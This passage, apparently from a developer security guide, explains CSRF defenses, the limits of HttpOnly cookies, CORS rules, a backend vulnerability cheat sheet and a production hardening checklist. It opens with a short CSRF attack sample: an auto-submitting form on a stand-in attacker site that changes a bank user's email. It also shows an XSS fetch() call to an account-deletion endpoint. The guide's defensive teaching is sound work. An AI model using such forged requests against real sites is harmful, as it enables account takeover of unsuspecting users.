without verifying request origin or requiring an anti-forgery token:

.. code-block:: html

   <!-- Attacker site (https://evil.example) auto-submits this form on page load -->
   <form id="csrfForm" action="https://bank.example/api/account/email" method="POST">
     <input type="hidden" name="email" value="attacker@evil.example" />
   </form>
   <script>document.getElementById("csrfForm").submit();</script>

In a secure application, the server validates a cryptographic synchronizer token
and configures modern cookie attributes:

In Django:

.. code-block:: html+django

   <!-- SECURE: Django template generates a hidden, unguessable session token -->
   <form action="/account/email" method="POST">
     {% csrf_token %}
     <input type="email" name="email" value="{{ user.email }}" />
     <button type="submit">Update Email</button>
   </form>

In Spring Security (Java):

.. code-block:: java

   // SECURE: Enforce CSRF token repository and SameSite cookie policies
   @Bean
   public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
       http
           .csrf(csrf -> csrf
               .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
           )
           .sessionManagement(session -> session
               .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
           );
       return http.build();
   }

In HTTP response headers:

.. code-block:: http

   HTTP/1.1 200 OK
   Set-Cookie: session_id=s8f41...; Path=/; Secure; HttpOnly; SameSite=Lax

.. legacy-anchor:: id21

CSRF Defenses
^^^^^^^^^^^^^

1. **Synchronizer CSRF tokens:** Issue a cryptographic per-session or per-request
   anti-CSRF token embedded in forms or custom request headers (``X-CSRF-Token`` /
   ``X-XSRF-TOKEN``) and validate it on every mutating request (``POST``,
   ``PUT``, ``PATCH``, ``DELETE``). Because the attacker's site cannot read
   the token from the target site under the Same-Origin Policy, the forged request
   fails validation.
2. **Configure ``SameSite`` cookie attributes:**

   * ``SameSite=Lax`` (modern default): Blocks cross-site cookie transmission on
     mutating requests (such as form POSTs) while permitting cookies on top-level
     navigation links.
   * ``SameSite=Strict``: Never transmits the cookie across different origins, even
     when following external links.

3. **Verify ``Origin`` and ``Referer`` headers:** On state-changing requests, verify
   that the HTTP ``Origin`` (or ``Referer``) header matches the application's
   expected hostname; reject requests where the origin is missing or foreign.
4. **Use non-ambient authorization headers for APIs:** Single-page applications
   and mobile clients sending tokens explicitly via ``Authorization: Bearer <token>``
   are immune to ambient browser cookie submission across origins.

.. _httponly-cookie-boundary:

The HttpOnly Cookie Security Boundary
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

A common architectural misconception is that configuring ``HttpOnly`` on session
cookies completely eliminates XSS or CSRF risks. While ``HttpOnly`` is a vital
defense-in-depth measure, it does not stop either threat on its own:

1. **HttpOnly Limitations During In-Session XSS:**
   The ``HttpOnly`` flag prevents client-side scripts from reading the cookie value
   via ``document.cookie``, effectively stopping attackers from exfiltrating the raw
   session identifier to external servers. However, the injected XSS payload is
   already running *within the trusted application origin*. The attacker script can
   issue asynchronous ``fetch()`` or ``XMLHttpRequest`` calls directly to backend
   endpoints (e.g., ``fetch('/api/account/delete', { method: 'POST' })``). The browser
   will automatically attach the ``HttpOnly`` session cookie to those requests! The
   attacker can therefore perform unauthorized transactions, modify account settings,
   and read internal API responses without ever seeing the cookie value.
2. **HttpOnly Limitations Against CSRF:**
   The ``HttpOnly`` attribute is designed solely to restrict client JavaScript
   access to cookies; it has **no effect on browser network transport**. When a user
   visits ``evil.example`` and that site submits a cross-origin form to ``bank.example``,
   the browser attaches all matching cookies—including ``HttpOnly`` cookies—to the
   outbound request. The server receives the valid cookie and executes the action.
   Defending against CSRF requires anti-CSRF tokens and ``SameSite`` attributes, not
   ``HttpOnly``.

.. note::

   **Defense-in-Depth Rule:** Always mark session cookies ``HttpOnly; Secure; SameSite=Lax``,
   while pairing them with strict **context-aware output encoding** and **CSP** to neutralize
   XSS, and **CSRF synchronizer tokens** to neutralize CSRF.

.. _api-cors:

Cross-Origin Resource Sharing (CORS) and Browser Access Control
---------------------------------------------------------------

By default, web browsers enforce the **Same-Origin Policy (SOP)**: JavaScript
running on ``https://app.example.com`` cannot read HTTP responses from a
different origin (scheme + host + port, such as ``https://api.other.com``) unless
the target server explicitly permits it. SOP protects users from malicious
websites silently reading authenticated cross-origin responses using ambient
browser cookies.

**Cross-Origin Resource Sharing (CORS)** is an HTTP header mechanism that lets a
server opt specific origins into reading its responses:

* **Simple Requests vs. Preflight Requests:** Standard ``GET``/``HEAD`` or plain
  ``POST`` requests without custom headers (such as ``Authorization`` or
  ``Content-Type: application/json``) are sent directly, and the browser checks
  ``Access-Control-Allow-Origin`` on the response. Requests using ``PUT``,
  ``PATCH``, ``DELETE``, ``Authorization`` headers, or ``application/json``
  trigger an automatic ``OPTIONS`` **preflight** request first:

  .. code-block:: http

     OPTIONS /v1/orders HTTP/1.1
     Origin: https://app.example.com
     Access-Control-Request-Method: POST
     Access-Control-Request-Headers: Authorization, Content-Type

  .. code-block:: http

     HTTP/1.1 204 No Content
     Access-Control-Allow-Origin: https://app.example.com
     Access-Control-Allow-Methods: GET, POST, PATCH, DELETE
     Access-Control-Allow-Headers: Authorization, Content-Type
     Access-Control-Allow-Credentials: true
     Access-Control-Max-Age: 86400
     Vary: Origin

**Critical CORS Rules and Misconfigurations:**

1. **Never combine ``Access-Control-Allow-Origin: *`` with credentials:** Browsers
   reject wildcard origins when ``Access-Control-Allow-Credentials: true`` is
   present. Always match against an explicit allowlist of trusted origins and
   set ``Vary: Origin``.
2. **Never blindly echo the incoming ``Origin`` header:** Reflecting any
   received ``Origin`` into ``Access-Control-Allow-Origin`` effectively disables
   SOP protection for every site on the internet.
3. **CORS is not API authentication or CSRF defense:** ``curl``, mobile apps,
   and server-side scripts ignore CORS headers completely, and browsers still
   dispatch simple cross-origin ``POST`` requests before checking response
   headers. Always enforce server-side authentication, authorization, and CSRF
   protections independently of CORS.

Backend Vulnerability Cheat Sheet
---------------------------------

Use this cheat sheet as a quick operational reference to recognize backend
weaknesses and apply the corresponding structural defense:

.. list-table::
   :widths: 24 38 38
   :header-rows: 1

   * - Vulnerability
     - Primary Defense Pattern
     - Implementation Check
   * - **SQL Injection (SQLi)**
     - Parameterized queries & prepared statements
     - Use bind parameters (``?`` or ``:name``); avoid string concatenation.
   * - **Broken Authentication**
     - MFA, login rate limiting, session rotation
     - Deliver session tokens via ``HttpOnly; Secure; SameSite=Lax`` cookies.
   * - **IDOR / BOLA**
     - Object-level authorization & tenant scoping
     - Scope queries by session user ID; return 404 on missing access.
   * - **SSRF**
     - Destination allowlists & private CIDR egress blocks
     - Resolve DNS before connection; drop RFC 1918 and ``169.254.169.254``.
   * - **Mass Assignment**
     - Dedicated request DTOs & field allowlists
     - Never bind requests directly to ORM entities; drop undeclared keys.
   * - **Insecure Deserialization**
     - Static typed schemas & safe parsers
     - Avoid native ``readObject()`` / ``pickle``; parse into explicit DTO classes.
   * - **Sensitive Data Exposure**
     - Log redaction, TLS in transit, encryption at rest
     - Mask ``Authorization`` headers in logs; enforce AES-256 for databases.
   * - **Cross-Site Scripting (XSS)**
     - Context-aware output encoding & strict CSP
     - Use safe DOM APIs (``textContent``); enforce ``script-src 'nonce-...'``.
   * - **Cross-Site Request Forgery (CSRF)**
     - Anti-CSRF tokens & SameSite cookies
     - Validate synchronizer token on mutating verbs; set ``SameSite=Lax``.

Core Defensive Rules
~~~~~~~~~~~~~~~~~~~~

1. **User input in SQL?** Parameterize immediately.
2. **User accessing an object?** Authorize ownership on the server.
3. **Server fetching a URL?** Validate domain and block private IP ranges.
4. **Request updating an object?** Allowlist fields with dedicated DTO schemas.
5. **Handling serialized payloads?** Validate types and parse into explicit final classes without native deserializers.
6. **Logging or storing data?** Redact secrets in logs and encrypt data in transit and at rest.
7. **Managing user sessions?** Enforce HTTPS, ``HttpOnly``, ``SameSite``, MFA, and rotate session IDs upon login.
8. **Rendering user input in HTML?** Encode context-aware outputs, use safe DOM APIs (such as ``textContent``), and enforce a strict CSP.
9. **Mutating state with browser cookies?** Enforce anti-CSRF synchronizer tokens and configure ``SameSite=Lax`` or ``SameSite=Strict`` cookie flags.

Production Hardening Checklist
------------------------------

- Serve all login, session, and API traffic strictly over **HTTPS (TLS 1.2+)**
  with HSTS enabled.
- Enforce **role and permission authorization** on every endpoint (for example,
  ``@PreAuthorize("hasRole('ADMIN')")`` in Spring Security), rather than
  relying on UI visibility alone.
- Validate schemas and bounds strictly at entry points (Bean Validation DTOs,
  Pydantic models, or DRF serializers), enforce ``Content-Type`` checks, reject
  unexpected fields, and return generic error envelopes externally instead of
  stack traces or SQL errors.
- Apply the **public API security baseline** on every internet-facing service:
  TLS 1.2+ with HSTS, header-based authentication, per-endpoint object and
  function authorization, rate limiting and payload size limits, strict schema
  validation, and redacted structured audit logging.
- Configure explicit **CORS** origins rather than ``Access-Control-Allow-Origin: *``
  with credentials.
- Enable **rate limiting** and structured security audit logging on login,
  token issuance, and password reset endpoints.
- Isolate server network egress: block internal network routing from worker
  nodes fetching remote resources.

Related Topics
--------------

- :doc:`Authentication and Authorization <../authentication/index>`
- :doc:`REST API Design Patterns <rest_api_design_patterns>`
- :doc:`Building REST APIs with Spring Boot <spring_boot/rest_apis>`
- :doc:`Backend Shipping Checklist <shipping_checklist>`
- :doc:`Production Launch Checklist <production_launch_checklist>`
